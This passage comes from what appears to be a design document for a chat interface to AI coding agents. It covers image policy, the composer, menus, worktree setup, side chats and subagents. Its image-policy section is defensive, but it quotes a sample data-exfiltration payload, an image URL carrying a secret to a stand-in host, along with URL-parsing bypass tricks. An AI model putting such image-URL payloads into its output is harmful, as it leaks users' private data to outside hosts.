  hash (`createHashRouter`, one route), and a fragment fires no
  `will-navigate`, so a `#…` link would replace the window with the router's
  404. A footnote's reference and its way back are buttons that scroll to their
  target inside the same item and move the keyboard there (`jumpWithin`); any
  other `#…` link is text. The allowlist prefixes every id (`user-content-`),
  so remark-rehype is told not to prefix them as well
  (`clobberPrefix: ''`), and a jump looks for the prefixed id.

## Images load only from allowed origins

Drawing an answer fetches every image URL in it, and a URL can carry data out
(`![](https://example.test/?q=<a secret>)`), from Markdown as much as from raw
`<img>`, a `<picture>`'s `<source>` or a `srcset`. The decision
(`markdown/imagePolicy.ts`), the owner's to override:

- **No proxy.** The app passes the origins images may load from
  (`imageOrigins`; `makeImagePolicy` keeps each http or https origin and drops
  anything else). By default there are none.
- An image loads only when its address is written out in full (`http://` or
  `https://`, checked on the text before it is parsed: `webAddress`), has no
  credentials in it, and is on an allowed origin. A relative address would
  load from the app's own origin, which nobody allowed, so it is refused; and
  so is `https:/host/x` or `https:host/x`, which parse with no base as `host`
  but which a page resolves against its own address, so a check of the parsed
  origin would send a signed-in request to the app's own origin.
- Every other image is never fetched: it is drawn as a link to it saying the
  image was not loaded, with its alt text and its host; as the same words in
  plain text when the address is not a web address, or when the image sits
  inside a link already (`[![](image)](address)`), since a link may not hold
  another.
- **A picture on the conversation's own computer** (`![a screenshot](/tmp/shot.png)`,
  which the harnesses' instructions tell agents to write) is the app's to read:
  with `loadLocalImage`, an absolute path (`localImagePath`, never `//host`) is
  drawn from the bytes the app hands back, as a `blob:` URL
  (`markdown/LocalImage.tsx`), and the page never loads the path. A press opens
  it in the lightbox, unless it sits inside a link. It is drawn at most 480px tall. It is drawn once
  decoded, and holds its last size while it loads again, so a row redrawn as it
  scrolls into sight does not move what the person reads; the timeline keeps
  their place as one above the view grows. Without it, or
  when the app reads none, it is a refused image like any other. The path is
  untrusted, so the app decides which files it reads; cloud-web gives none.
- A `srcset` is kept only when it is a simple list (`allowedSrcset`): split
  on every comma, each candidate is a URL alone or a URL then one width or
  density descriptor (`640w`, `2x`, `1.5x`), no URL holds whitespace, a comma
  or a parenthesis, and every URL may load by the rule above. Anything else
  drops the whole `srcset` (an `<img>` keeps its `src`, checked on its own).
  The policy never tries to read a `srcset` as HTML does: HTML lets a URL hold
  commas and a descriptor hold parentheses, and a reader that differs from it
  in the least (a depth count, where HTML's first `)` closes every `(`) checks
  URLs the browser never uses and passes one it does. A kept `srcset` is
  written out again as the policy read it. The allowlist keeps `srcset` on a
  `<source>` only, with any URL; a `<source>` whose `srcset` is dropped goes,
  and so does every `<source>` of a picture whose `<img>` was refused. An
  allowed image loads lazily and without a referrer.
- An attachment's preview (`attachmentPreviewUrl`, which the app answers) is
  drawn only from a `blob:` URL or a raster `data:` image, which the app made
  and which reach no network; in a thumbnail and in the lightbox alike, every
  attached image is drawn by `attachments/AttachmentImage.tsx`, which asks
  `attachmentPreviewAllowed` first. An agent's `data:` image in Markdown is
  refused like any other.

It is enforced in the renderer, twice: a rehype pass after the allowlist
(`markdown/rehypeImagePolicy.ts`) rewrites the tree, and the components that
draw `<img>` and `<source>` check again. A content security policy on the
app's page (`img-src`) is welcome as a third wall, but the view does not rely
on one.

## The composer

`composer/ConversationComposer.tsx`, below the timeline. What it shows is read
from the projection (`composer/facts.ts`, `composerFacts`): whether a turn runs
(a run preparing, starting, running or waiting), the messages waiting in the
queue, and the requests a turn waits on, once each (an approval or an agent's
questions whose item still waits and whose runtime request is still pending).
A queued message is a queued run and its message, with no turn item until its
turn starts (the host's `threadRuntime.test.ts` checks that shape), so the
queue is read from the projection's `runs` and `messages`, as t3's chat lists
it (`getUserQueuedThreadRuns`): every queued run, by its queue position, but
one carrying a subagent's report or a provider's notification, each with the
run that carries it (`QueuedMessage`).

- **The box** is one card, as t3's is: the files attached at its top, the
  text, and a row under it with Attach (a paperclip) on the left and, on the
  right, the app's own controls (`controls`, `.cui-composer-controls`: its
  model picker), then the round Send and Stop. Send is Queue while a turn
  runs, and Send again for a message the host did not confirm. While a turn
  runs, Stop shows alone until something is typed or attached, then Queue
  joins it before Stop, so Stop never moves and stays in reach. Every button
  there is an icon (`composer/icons.tsx`, drawn here, hidden from a screen
  reader) whose name is text only a screen reader reads, with the same name as
  a tooltip, so the names stay "Attach", "Send", "Queue", "Send again" and
  "Stop". The keys are not drawn: they are the text's description
  (`KEYS_HINT`, `aria-describedby`), for a screen reader. Its placeholder
  is t3's (`composer/placeholder.ts`, `composerPlaceholder`): what the box is
  for, then the words that open its menus, "Ask anything. @ files, $ skills,
  / commands", and while a turn runs "Queue a message for after this turn"
  before them. It names only a menu that opens: none where the app hands no
  `menus` in (an ended session, the website's demo: "Ask anything"), and no
  `@` without its `searchPaths` ("The menus", below).
- **Commands are data.** The composer names each one as `conversation-client`'s
  `ComposerCommand` (`send-message`, `interrupt`, `answer-approval`,
  `answer-questions`, `resume-queue`, `send-queued-now`, `remove-queued-message`), imported as a
  type only, since `operations` reaches the
  socket client; the app's runner (`ComposerCommandRunner`) runs it and settles
  once the host took it. Nothing else of the client's is run here: the
  composer reads `state/composer-dispatch` (a message queues while a turn
  runs), `state/thread-queue` (what may join that turn), `state/pending-user-input` (a question's answers from what was chosen
  or typed) and `errors` (`errorDisplayMessage`), none of which reaches the
  socket.
- **A refusal shows the host's words** (`refusalText`: the error's marked text,
  else its `message`), under the message box or the request it answers; the
  host refuses any command it does not offer, and a conversation that has
  ended refuses every one with its own sentence. A refusal to run the queue
  shows under the queue's heading, and one to remove or send a message under
  that message.
- **The composer names every id** (`composer/ids.ts`, a UUID from the page's
  `getRandomValues`, so none can take the host's own `consola-host:` prefix). A
  message the host did not confirm (refused, or not answered within the
  client's 60 seconds) stays in the box with the reason, and sending it again
  unchanged sends the very command again, ids included, so a message the host
  did take runs once; an edit makes it a new message. A ⌘Enter into a turn that takes no more messages is
  the exception (`steerRefused`, by the host's `TURN_TAKES_NO_MESSAGE`): the orchestrator keeps a refusal by the command's id, so
  sending it again makes a new message. The draft holds that
  command (`composer/draft.ts`), so the same holds across a remount when the
  app keeps the draft. The same answer to a request pressed again keeps its
  id; another answer gets a new one. A stop, Run now, Send now and Remove are each a new
  command each time: once the host took one, what it acted on goes.
- **Sending.** Enter sends (the text trimmed, never empty), Shift+Enter breaks
  the line, and Enter while an input method composes is the method's, as the
  desktop's prompt composer reads keys. While a turn runs, a message queues
  (`dispatchMode: 'queue'`) and Stop interrupts the turn (`interruptThreadTurn`
  with the projection). A stop holds the queue, as t3's does, and the
  orchestrator lets the held messages go with the person's next message, which
  runs after them, so the queue then says so. A thread's first message seeds
  its title (`titleSeed`), as t3's chat sends it. Nothing is sent before the
  thread's first projection, or once the host refused the thread, and a
  message over t3's limit (`PROVIDER_SEND_TURN_MAX_INPUT_CHARS`, 120,000
  characters) is refused before it is sent, saying it is too long (`tooLong`),
  rather than reaching the host as a frame too large for its socket. The text
  is a `<textarea>`'s, sent as typed and never drawn as HTML.
- **Send now.** While a turn runs that can take it, each of the person's queued
  messages has Send now (`send-queued-now`), which sends it into that turn; the
  row says `SENDING_NOW_NOTE` from the press until it goes. It is offered from the
  turn's start: a run reads as running some seconds before its CLI starts the
  turn, and the orchestrator keeps a message sent then until it does. ⌘Enter or Ctrl+Enter in the
  box sends what is typed the same way (`dispatchMode: 'steer'`), and with
  Shift, or in an empty box, sends the first queued message. `facts.ts` reads
  what is offered (`sendNow`, `canSteer`, from `state/thread-queue`): nothing
  while the turn waits on the person (a live approval or question: a message
  never answers one by accident, and the host refuses or queues it too), once a stop was asked, for a fresh session's
  message, or for one the host sent. A slash command joins no turn: its button
  is Run next, and typed, it queues. While a menu is open, ⌘Enter picks from it and
  sends nothing. Over a `/compact`, Send now skips the
  compaction, as t3's does. Either modifier counts on every machine, since the
  view may not read `navigator`.
- **The queue.** Each queued message the person sent has Remove
  (`remove-queued-message`, by the run that carries it: `queued-run.cancel`),
  while a turn runs and once a stop held it, described by its own text for a
  screen reader. Once the host took a Remove, the row sends nothing more
  until it goes. A message the host queued itself (an agent run's report of
  an agent it dispatched, or a follow-up it fenced: a message id under
  `HOST_MESSAGE_PREFIX`, the host's `HOST_ID_PREFIX`, which `facts.test.ts`
  holds it to) is listed, since it runs too, with `NOT_REMOVABLE_NOTE` in
  Remove's place (`QueuedMessage.own`): the host refuses to remove or start
  one (`QueuedRunRefused`). A held queue has Run now beside its heading
  (`resume-queue` with no run named: `queue.resume`, which lets every queued
  run go and starts the first, the rest after it in order). The host offers
  `queued-run.start` too (one run of the queue, out of its order, only once
  the stopped turn has ended), which the composer does not send. The host
  words t3's refusals of these where t3 names what Consola does not offer
  (its `hostRefusalWords`).
- **Requests are answered in place,** above the message box. An approval
  shows Approve and Decline as buttons and its other answers under "More", as
  t3's chat does: the provider's own answers, each with its warning, or t3's
  four (`DEFAULT_APPROVAL_OPTIONS`), whose `cancel` reads "Decline and stop",
  since it also stops the turn (Claude's adapter answers it with
  `interrupt: true`). Questions are a form (a radio or a checkbox per option,
  the person's own words where the question takes them, as the last row). An
  option is its whole row; a label's closing "(Recommended)" is drawn as a
  badge, and what is sent stays the option's own value. The questions scroll
  past half the window's height, so the card's button stays in view. A request the
  provider no longer waits on (an asynchronous question, such as Codex's, or
  any request still pending when the host restarted, which recovery turns into
  one) is answered the same way, and the orchestrator sends the answer on as
  the person's next message: a question takes any answer, an approval only a
  refusal (`MESSAGE_APPROVAL_DECISIONS`), and the card says so. One the
  provider can no longer take says why and offers nothing. Its text is the
  agent's: a command as text, a question as untrusted Markdown.
- **The keyboard.** The composer never takes it as it mounts unless the app
  says the person asked (`autoFocus`, read once). When what holds it goes away
  (Stop once the turn ends, Queue once there is nothing to queue, a request
  once it is answered, Run now once the queue runs, a queued message once it
  is removed or its turn starts) it moves to the message box, from the going
  element's layout cleanup, before React removes it. Pressing Send leaves it
  in the box. A button whose command is on its way,
  or that has nothing to send, says so with `aria-disabled` and looks it
  through Radix Themes' `data-disabled` styles (`composer/unavailable.ts`; a
  press then sends nothing), never `disabled`, which would drop the keyboard to
  the page.
- **Ended.** `phase` `ended` or `stored` draws no composer, only
  `ENDED_LINE`.
- **Attachments**, where the app says the host stores uploads
  (`allowAttachments`, off by default; `composer/attachments.tsx`):
  Attach opens the page's file picker, and a file pasted into the box or
  dropped on the conversation is taken too (text pasted with it goes into the
  box). Each file is checked as it is attached with the wire's rules
  (`attachmentRefusal`, `attachmentsRefusal`: too large, images too large
  together, more than 128 MiB in all, an empty file), and one refused is said
  in the card under the text, never attached. A file is sent as an image when
  it is PNG, JPEG, GIF or WebP, else as a file; a pasted one with no name is
  `pasted image.png` or `pasted file`.
  The row at the card's top draws them as t3's chat does
  (`attachments/AttachmentStrip.tsx`): an image as a 64px square thumbnail
  with no text, from a `blob:` URL of its own file, made and released in its
  own effect and drawn only through `attachmentPreviewAllowed`; any other file
  as a tile as tall, with a file's mark, its name and its size. Each has a
  round × on its top right corner (the keyboard goes back to the box). No name
  is drawn on a thumbnail, so its buttons carry it ("Preview <name>", "Remove
  <name>"), and its image's alt text. On hover, or with the keyboard on it, a
  thumbnail dims and shows a magnifier; pressing it opens the lightbox
  (`attachments/Lightbox.tsx`, Radix Themes' `Dialog`): the row's images one
  at a time over the whole window, fitted to it on a near-black scrim, a round
  Close at the top right, ‹ and › at the edges when there are several (going
  round from the last to the first), and a caption naming the image and its
  place ("Screenshot.png (1/2)", the name alone for one image). Escape, Close
  or a press on the scrim closes it, ← and → move, and those keys go no
  further, so an app's own shortcuts do not fire too. It holds the keyboard
  while open (Close first) and gives it back, as it closes, to the thumbnail
  of the image it showed last. Radix draws a dialog in a portal at the page's
  root with no layer of its own, so the lightbox is drawn inside a layer the
  view puts there (`.cui-overlay-layer`, `z-index: var(--cui-overlay-layer,
  1000)`), never by styling Radix's own elements.
  **The whole conversation is the drop area.** `ConversationDropArea`
  (`composer/dropArea.tsx`), around the timeline and the composer, follows a
  drag of files (`dataTransfer.types` holding `Files`; a text drag keeps its
  own way) and hands a drop anywhere on it to the composer inside, which
  attaches it with the same checks (`attachFiles`). The composer finds the
  area through a context and registers what it takes only while it takes
  files at all (`allowAttachments`, and the conversation live), so the app
  passes nothing twice; while files are over it, the area draws a dashed
  accent outline around the conversation and the composer a pill in its card
  ("Drop files to attach", `DROP_FILES_WORDS`). It never flickers across the
  elements inside (a count of the elements entered, and a leave whose
  `relatedTarget` is still inside keeps it), and it ends when the drag leaves
  for an element outside or out of the window, on a drop or a `dragend`
  anywhere in the page, and after `DRAG_GONE_MS` (a second) with no
  `dragover`. Every drag of files over it is cancelled (`preventDefault` on
  `dragover` and `drop`), with `dropEffect` `none` where nothing takes it now,
  so the browser never opens a dropped file in place of the app (Electron
  would load it into the window). The draft holds the files
  (`ComposerAttachment`, with the `uploadId` made as it was attached), the
  message carries each to upload (`toUpload`, read a chunk at a time), and
  `conversation-client` uploads them before the message. A message of
  attachments alone may be sent; the same text with the same attachments,
  unconfirmed, is the same command again, and removing or adding one makes it
  a new message.
- **Not offered:** attachments in an answer to a question (the wire carries
  them, `attachmentsByQuestionId`, and the host checks them, but no card
  offers them), editing a queued message (the host does not offer
  `queued-run.edit`: Remove it and write it again), `@`
  mentions of threads, machines or models (a session's host serves its one
  thread, so a thread mention names nothing it knows, and the model is the
  app's to pick, with `ModelPicker` in `controls`, and to hand in as
  `modelSelection`; `@` lists the session folder's files), and t3's `#` pull
  requests.

## The usage limit

`composer/UsageLimitBanner.tsx`, with its words and data in `composer/usageLimit.ts`:
while the conversation's harness is stopped on its usage limit, a strip
attached to the top of the message box says so, as t3's chat drew one
(`UsageLimitRecoveryBanner`). The app hands the facts in (`usageLimit`,
`ComposerUsageLimit`); the view decides nothing about the limit itself.

```tsx
<ConversationComposer
  usageLimit={{
    resetsAt,                                   // epoch ms, or null: the harness gave no time
    resume: { on: armed, change: setArmed },    // optional: carry on by itself at the reset
    snooze: { on: snoozed, change: setSnoozed }, // optional: out of the way until the reset
  }}
  …
/>
```

- **What it says.** A gauge read to the full, "Usage limit reached"
  (`USAGE_LIMIT_TITLE`), then "Resets at 18:00 · in 2h 14m": the time in the
  page's own words (the clock alone today, the weekday within the week, else
  the date, `resetClockWords`) as a `<time>`, and how long until then in whole
  minutes, hours and days (`untilWords`), "any moment now" in the last minute.
  Once the person chose to carry on, "Picks up where it left off at 18:00";
  snoozed, "Snoozed until it resets at 18:00". With no reset time, "The CLI gave
  no reset time" (`NO_RESET_TIME_WORDS`): nothing here guesses one.
- **The choices** are the app's, each drawn only where handed in: "Resume at
  reset" and "Cancel auto-resume" (`resume`), "Snooze until reset" and "Wake now"
  (`snooze`), quiet grey text buttons on the right (Radix ghost buttons, size 1,
  wrapping below the words on a narrow pane). Neither shows with no reset time,
  or once the reset has come: each waits for it. A press calls `change` with
  the other state; one at a time, the pressed button `aria-disabled` until it
  settles (never `disabled`), its words following the app's next facts. A
  rejection is said in the app's words under the strip (`role="alert"`).
  Which choices there are is the app's rule, not the view's: the desktop hands
  in no `resume` for a settled conversation, which it never resumes, as t3's
  chat offered no resume for a settled thread.
- **Calm.** The countdown reads again only as each minute passes (`nextTick`,
  one timer), never by the second. It comes in once, rising 4px from behind the
  box as it fades in (`cui-limit-in`, 220 ms), and the needle settles against
  the end of its dial (`cui-gauge-settle`); with `prefers-reduced-motion` it is
  simply there.
- **For a screen reader** the composer keeps a polite status region of its own
  on the page while live, empty until a limit comes, so the strip's words are
  announced as it comes (`usageLimitAnnouncement`: the title and when it
  resets, never the countdown, which is `aria-hidden`); the strip itself is a
  labelled `section` ("Usage limit"), no live region.
- **The keyboard.** The strip takes none as it comes. Drawn before the box,
  its choices come before the box in the keyboard's order. A pressed choice
  keeps the keyboard as its words change, and when the strip goes with the
  keyboard in it, the keyboard goes to the box (its layout cleanup, as the
  composer's other parts that go).
- An ended or stored conversation draws no strip.

## The checkout strip

`composer/CheckoutStrip.tsx`, with its words and data in `composer/checkout.ts`:
where a conversation works, in a quiet row under the message box, where the
app's host makes worktrees for its conversations (the desktop's machine host
started with a worktrees folder). The app knows the checkout and keeps the
person's choice; the view decides nothing about the repository. Cloud-web
passes none, and draws none.

```tsx
<ConversationComposer
  checkout={{
    locked: folderIsAWorktree,              // read only: says `where`, offers nothing
    where: { folder, branch, worktree },    // where it works now
    choices: ['current', 'new-worktree', 'previous-worktree'],
    chosen,                                 // the person's choice, else the workspace's default
    previous: { folderName, branch },       // the worktree another conversation worked in last, or null
    bases, base,                            // the branches a new worktree may start from, local then remote
    startFromOrigin,                        // null where there is no remote: no switch drawn
    choose, chooseBase, setStartFromOrigin, // the app keeps each
    start: workspaceStartFor({ chosen, base, startFromOrigin, previousPath }),
  }}
  …
/>
```

- **The choice** is a chip naming it (a folder for the current checkout, a
  folder with a branch in it for a worktree) that opens Radix Themes'
  `DropdownMenu` above it: the choices as radio items in their order
  (`CHECKOUT_CHOICES`), each with what it works on beside it (the current
  branch; the previous worktree's folder). The previous worktree is offered
  only when there is one, and one choice alone is said, not offered
  (`offeredChoices`). Beside the chip, the current checkout's branch, or the
  previous worktree's folder and branch.
- **A new worktree** adds its base, a chip ("From main", `fromBaseWords`;
  "Choose a base" with none) that opens a panel above it, as the model
  picker's list is: a search box that keeps the keyboard (`role="combobox"`,
  the rows its `aria-activedescendant`) over the app's branches, matched word
  by word in any case (`matchingBases`), at most `BASES_SHOWN` with the rest
  counted. Up and Down move, Enter or a press picks, Escape closes; each
  opening starts on the base chosen, its search empty, and the panel gives the
  keyboard back to its chip as it closes. Where there is a remote
  (`startFromOrigin` not null) a small Radix `Switch` beside it, labelled
  "Start from origin" and described by what it does, says whether the base is
  fetched from origin first.
- **What the first message carries.** `workspaceStartFor` turns the choice
  into `@consola/conversation/worktrees`' `ConversationWorkspaceStart`:
  nothing for the current checkout, `worktree` with the base and
  `startFromOrigin`, `existing_worktree` with the previous worktree's path.
  The composer adds it to the thread's first message alone
  (`firstMessageWorkspace`: `facts.firstMessage`, never once locked), and
  `conversation-client` sends that message as a deferred start, whose run
  waits while the host prepares the worktree ("Worktree setup"). A choice the
  app could not describe (`start` null: a new worktree with no base) is
  refused before anything is sent, in words (`checkoutProblem`), never sent as
  the current checkout. A first message the host did not confirm, sent again
  with another choice, is a new message (`sameWorkspace`); once the thread has
  a run, only its text and files count, as for any message.
- **Not read yet** (`pending`, `ComposerCheckoutPending`): while the app has
  not read where the conversation may work, the first message is never sent
  to the current checkout by default. The strip says so
  (`CHECKOUT_NOT_READY_WORDS`), and a first message is refused in the same
  words (`checkoutProblem`) and stays in the box; once the read failed
  (`retry` given) it says so (`CHECKOUT_READ_FAILED_WORDS`) with Try again.
  The app hands in what it read, and the message is sent. The desktop holds
  the message only where new conversations get a worktree; where the
  workspace's default is the current checkout it hands none, and the message
  goes as it always did.
- **Read only** (`locked`: the app sets it for a folder that is a worktree
  already): a worktree by its folder's name, else "Current checkout", and its
  branch, the full path as the title, said whole for a screen reader
  (`lockedWords`: "Works in the worktree <name>, on <branch>"), with nothing
  to press.
- **Gone once the thread has a run** (`shownCheckout`): the composer draws no
  strip from the first message on, whatever the app hands in, as it draws none
  while that message waits on its worktree (the setup card says it). Where the
  conversation works is the app's to say elsewhere: the desktop's info panel
  and sidebar name the worktree and its branch.
- **The keyboard.** The strip takes none as it mounts, nor as the choice
  changes: the composer keeps it. A menu or panel the person opened hands it
  back to its chip as it closes.

## Worktree setup

`composer/WorktreeSetupCard.tsx`, with its words and data in
`composer/worktreeSetup.ts`: the worktree a first message waits on, as a card
of its own just above the message box, wholly above it, so its last stage is
never under the box (several stages make it taller than the usage-limit
strip, which the box may overlap by its edge). The app
hands in what the host reports and the way to act; the failure is read from
the thread.

```tsx
<ConversationComposer
  worktreeSetup={{
    snapshot,                                  // conversation-client's followWorktreeSetup, or null
    failed: worktreeSetupFailure(projection),  // a preparation that failed or was cancelled
    act: (action) => run(worktreeSetupAction(threadId, action)), // rejects with the host's words
  }}
  …
/>
```

- **While it is set up** (the snapshot's phase `running`): "Setting up a
  worktree", the branch and the base, the stages as the host reports them, but
  a setup script's, which Consola never runs (`shownStages`: fetching the
  base, checking out the files with how far, submodules, starting the agent),
  each with a mark of how it stands and that state in words for a screen
  reader; and Cancel and "Work in the current checkout".
- **After a failure or a cancel**, read from the thread
  (`worktreeSetupFailure`: the latest executed run failed with a workspace to
  prepare, never started, and the host's failure item with
  `ORCHESTRATION_V2_WORKSPACE_PREPARATION_FAILURE_CODE`, the one item
  `prepared-run.retry` takes), so it is said after a restart, when no snapshot
  is held: what the host said, then Retry and "Work in the current checkout".
  A cancel the snapshot still holds is headed as one. A failure goes once the
  run prepares again, or a later run has run past it.
- **Nothing else**: a setup that finished, or one cancelled to work in the
  current checkout (its run goes on), draws no card; the timeline shows the
  run.
- **One move at a time**, as the usage-limit strip's choices: the pressed
  move `aria-disabled` (never `disabled`) until the host answered, a refusal
  said in the host's words under the card (`role="alert"`).
- **The keyboard.** The card takes none as it comes. A move that goes with
  the keyboard on it (Retry once it prepares again) hands it to the box, and
  so does the card when it goes. **A screen reader** is told what it says
  through a polite status region of the composer's own
  (`worktreeSetupAnnouncement`), never each stage's progress; the card is a
  labelled `section` ("Worktree setup").
- **Calm.** It rises in once (`cui-limit-in`); the stage under way turns its
  ring (`cui-spin`); with reduced motion nothing moves.

## The menus

`composer/menus.tsx`: t3's chat's `/`, `$` and `@` menus, which an
app turns on by handing the composer `menus` (`ComposerMenusSource`). What they
list and do is `conversation-client`'s (`./composer-menu`: t3's trigger
rules, scores, labels, words and inserted text); the view draws them and keeps
the keys.

```tsx
const menus: ComposerMenusSource = {
  provider: thread.provider.driver,          // each row's id, as t3's
  catalog,                                   // conversation-client's composer catalog, as it changes
  checkCatalog: () => run(keeper.check),     // looks again as the person types in a menu
  reloadCatalog: () => run(keeper.reload),   // after `/reload-skills` or `/reload-plugins` is sent
  searchPaths: (query, signal) => runtime.runPromise(searchComposerPaths(query), { signal }),
  freshContext: config.environment.capabilities?.freshContext === true,
};
```

- **Which word opens which**: `/` the commands (not for a path such as
  `/usr/bin`), `$` the skills (not for money, `$5`, `$10k`, `€9.99`), `@` the
  files. Typing opens the menu of the word at the caret, moving the caret only
  closes it, and Escape dismisses it until another word is typed (t3 knows a
  word by where it starts, so the same word growing stays closed).
- **`/`** lists `/model`, `/clear` (only once the thread has messages, no
  request waits and the host has `freshContext`; it hides the harness's own
  `/clear`), the harness's commands for the session's folder (only at the very
  start of a message; `/compact` only standing alone) and its skills as
  `/skill:name`. Anywhere else `/` lists skills alone. **`$`** lists the
  skills a person may run, once each, with their source's badge. **`@`** lists
  the folder's files and folders, each by its name with its folder beside it,
  searched by the app as the word changes (the client waits 120 ms; an older
  search is aborted), a bare `@` too.
- **Keys**: ↑ and ↓ move round the rows, Enter or Tab picks the highlighted
  row, else the first, Escape closes; a click picks (the press keeps the
  keyboard in the box), the pointer highlights. The box keeps the keyboard and
  names the highlighted row (`aria-activedescendant`, the rows a `listbox`),
  which scrolls into view. With no rows, the menu says t3's words: "Searching
  workspace skills..." while the folder is scanned, "No matching command.",
  "No skills found. Try / to browse provider commands." and "No matching files
  or folders.".
- **A pick** writes `/name `, `$name ` or a Markdown link to the file
  (`[name](relative/path) `), swallowing one space already after the word, and
  leaves the caret after it. `/model` removes its word and opens the model
  picker drawn in `controls` (`ModelPicker` registers with
  `ComposerModelPickerContext`). No chip was pressed then, so as the panel
  closes (Escape, a model or a level picked) the keyboard goes back to the box,
  the caret where it was (`returnFocusRef`), where Radix would focus the chip; a
  press outside the panel leaves the keyboard where it went, and a panel the
  chip opened still gives it back to the chip. `/clear`, chosen or sent alone, arms a fresh
  context (`ComposerDraft.freshContext`, so it outlives a remount with the
  draft): a banner says "Your next message starts a fresh session", with "Keep
  the current session" to undo it, and the next message carries
  `freshContext: true`, so the harness starts a new context in the same
  thread, the earlier messages still drawn. A message that carried the arm
  spends it.
- **`/side` and `/btw`**, where the app starts side
  chats (`menus.sideChat`, `ComposerSideChats`: why not now, t3's
  `sideChatDisabledReason`, or null, and `start`, which the app runs with
  `conversation-client`'s `startSideChat`): listed at a message's start only,
  "Ask a side question in a new side chat" and "Same as /side", or the reason
  side chats are not available, and a pick writes `/side ` (or nothing, while
  they say why not). Sent, `/side <text>` or `/btw <text>` starts a side chat
  with the text and the draft's attachments (its title seeded by the text, or
  the first file's name), before anything else the text could be: never a
  message to the thread, whatever waits in it (a question, an approval), and
  never `/clear`'s arm, which stays. The box clears as it starts and is read-only
  until it settles; one that did not start gives the draft back and says
  `SIDE_CHAT_NOT_STARTED` with the reason (none where another start was under
  way), and where side chats say why not, the draft stays and the reason is
  said, so `/side` text is never lost. A bare `/side` starts an empty side
  chat, as t3's did. The app opens the side chat once started.
- **Chips** (`composer/chips.tsx`): in the box, a backdrop laid out as the text
  is draws a chip under each `$skill` and file link followed by a space
  (`collectComposerInlineTokens`), the text itself still a `<textarea>`'s; in a
  person's sent message, a file link is a chip naming its file (its path the
  title, never a link) and a `$skill` the harness lists (the timeline's
  `skills`) a chip naming the skill. Every user message draws them so, an
  app's or the host's too, under the line that says who sent it, and inside a
  host's message's fold. On the wire both stay plain text.

## Side chats

`sideChats/SideChatView.tsx`: a session's side chats as an app shows
them beside its conversation (the desktop's side panel tab, cloud-web's panel
beside the chat). t3 gave each side chat its own tab of its right panel
(`RightPanelTabs.tsx`); here they are one view: a `tablist` with a tab per side
chat, oldest first (several titled alike, t3's "Side chat", are numbered), and
the chosen one's timeline and composer, the conversation's own, in a drop area
of its own. The app follows the chosen side chat's thread
(`conversation-client`'s `followSideChats` and `followThread`) and hands the
view the timeline's and the composer's props as it does the conversation's;
the view opens no connection. ← and → move between the tabs (round, Home and
End to the ends), choosing as they move; the view takes the keyboard on no
other occasion, so a side chat started from the conversation's composer leaves
the keyboard there. With none, it says how to start one (`NO_SIDE_CHATS_WORDS`).
A side chat's own composer gets no `/side` (side chats do not nest: the app
hands it a reason). Tests: `sideChats/sideChats.browser.test.tsx` (the rows and
their reason, the send path before a waiting question, a failed start's draft
given back, a draft kept where side chats say why not, a bare `/side`; the
view's tabs, numbering and keys).

## Subagents

A subagent's work is a thread of its own on the host. `subagents/` draws it as t3's chat does, in
Consola's look (Linear, "Agent UI · Spec: Subagents in the conversation, as t3 draws them").

```tsx
<SubagentStage depth={path.length} viewKey={shown ?? conversationId}>
  {shown === null ? (
    <>
      <ConversationTimeline
        onOpenSubagent={openSubagent}     // (threadId) => the app follows and shows it
        providers={providers}             // optional: the model's name in the hover card
        returnToSubagent={cameBackFrom}   // set as the person goes back, see below
        onReturned={() => setCameBackFrom(undefined)}
        …
      />
      <ConversationComposer … />
    </>
  ) : (
    <SubagentView
      threadId={shown}
      title={title}                       // its name, as its row has it
      parentTitle={parentTitle}
      task={record.prompt}                // optional: for a thread with no message of it
      timeline={timelineProps}            // its thread's, as the conversation's; null: not yet
      agent={subagentTimingOf(projection)} // how it stands; null: not started
      driver={driver} providerName={name} modelLabel={model} effortLabel={effort}
      onOpenParent={goBack}
      onAnswer={waits ? goToTheConversation : undefined} // optional: see below
      takeFocus={thePersonOpenedIt}
    />
  )}
</SubagentStage>
```

- **The ring is the status** (`SubagentAvatar`). Faint: queued, idle. A quarter arc that travels:
  working (still: waiting). Green with a check: done. Red with a cross: failed. Grey: stopped. One
  seen to finish closes its arc once (`RING_CLOSING_MS`): the same element changes state, so a row
  drawn already done, and one that scrolls away and back, plays nothing. The status is always said
  in words too (`subagentStatusWord`). In a record that was cut off, or with no host, what was under
  way is "Not finished" and nothing moves.
- **A row** (`SubagentRow`) is two lines: the title, and what it does now, or its answer, or its
  status word (`subagentLine`). It reads the thread's own record of the subagent
  (`projection.subagents`) before its item, which is older. New words take the old ones' place
  without moving anything (`NowLine`), at most every 450 ms, and a path keeps its file's name in
  sight. Every time ticks on one clock (`clock.ts`). A card opens on hover (Radix `HoverCard`).
- **Several started together** are one row, closed at first, which opens to a row each in one box
  (its own list, never the work log's). One that another in the group started is indented under it:
  Claude lists a subagent's own subagents on the session's thread (`parentNodeId`).
- **A row opens** its thread when the app opens threads (`onOpenSubagent`) and the subagent has one
  (`childThreadId`). Otherwise it opens its task and answer in place, as a step does: cloud-web, a
  stored record and an older host keep that.
- **`SubagentView`** takes the place of the conversation and its composer: a line at the top that
  goes back, the task as one folded line, the thread's own timeline, and a bar where the composer
  would be, with nothing to write in. It opens no connection. Nested subagents open from it.
- **The conversation may wait on the person meanwhile**, for an approval or an answer that nothing
  here can give. An app that sets `onAnswer` then draws a strip over the bar that says so, in a
  status region too, and goes there (`SubagentBar`). It takes no keyboard.
- **A subagent its harness runs has no runs.** `withSubagentTurns` (`runless.ts`) gives each of its
  turns one, so the entries read it like any thread: "Working for", "Thinking", and a fold with the
  answer left standing once its root turn ends. Nothing but the timeline reads those runs. Claude
  says a subagent is done a moment before its answer is in its thread: until it comes, for at most
  `ANSWER_LANDS_MS`, the thread stays drawn as at work (`useDrawnThread`).
- **Going back.** The parent's timeline is unmounted while a subagent shows: hidden with
  `display: none` the virtualizer would measure every row at 0, and a desktop pane unmounts on a tab
  switch anyway. As it goes it keeps its place (`places.ts`: how far it was scrolled, how tall its
  rows were), and a timeline mounted with `returnToSubagent` opens there instead of at its end. The
  subagent's row (or its closed group's) is lit for a moment, scrolled into sight if it is not, and
  takes the keyboard; with no row left (its turn folded meanwhile), the list takes it. Then
  `onReturned` is called, once, and the app clears the prop: a timeline mounted again with it would
  come back again. The list follows its end again only two frames later, once the rows around it are
  measured: what came meanwhile is still guessed at until then, and the end would look in sight.
- **Focus.** `takeFocus` puts the keyboard on the way back, once, as the view mounts. An app sets it
  only when the person opened the subagent, and not on the way back up from a nested one. A view the
  app shows again (a tab switched back to) takes it to its list instead: the timeline's `autoFocus`.
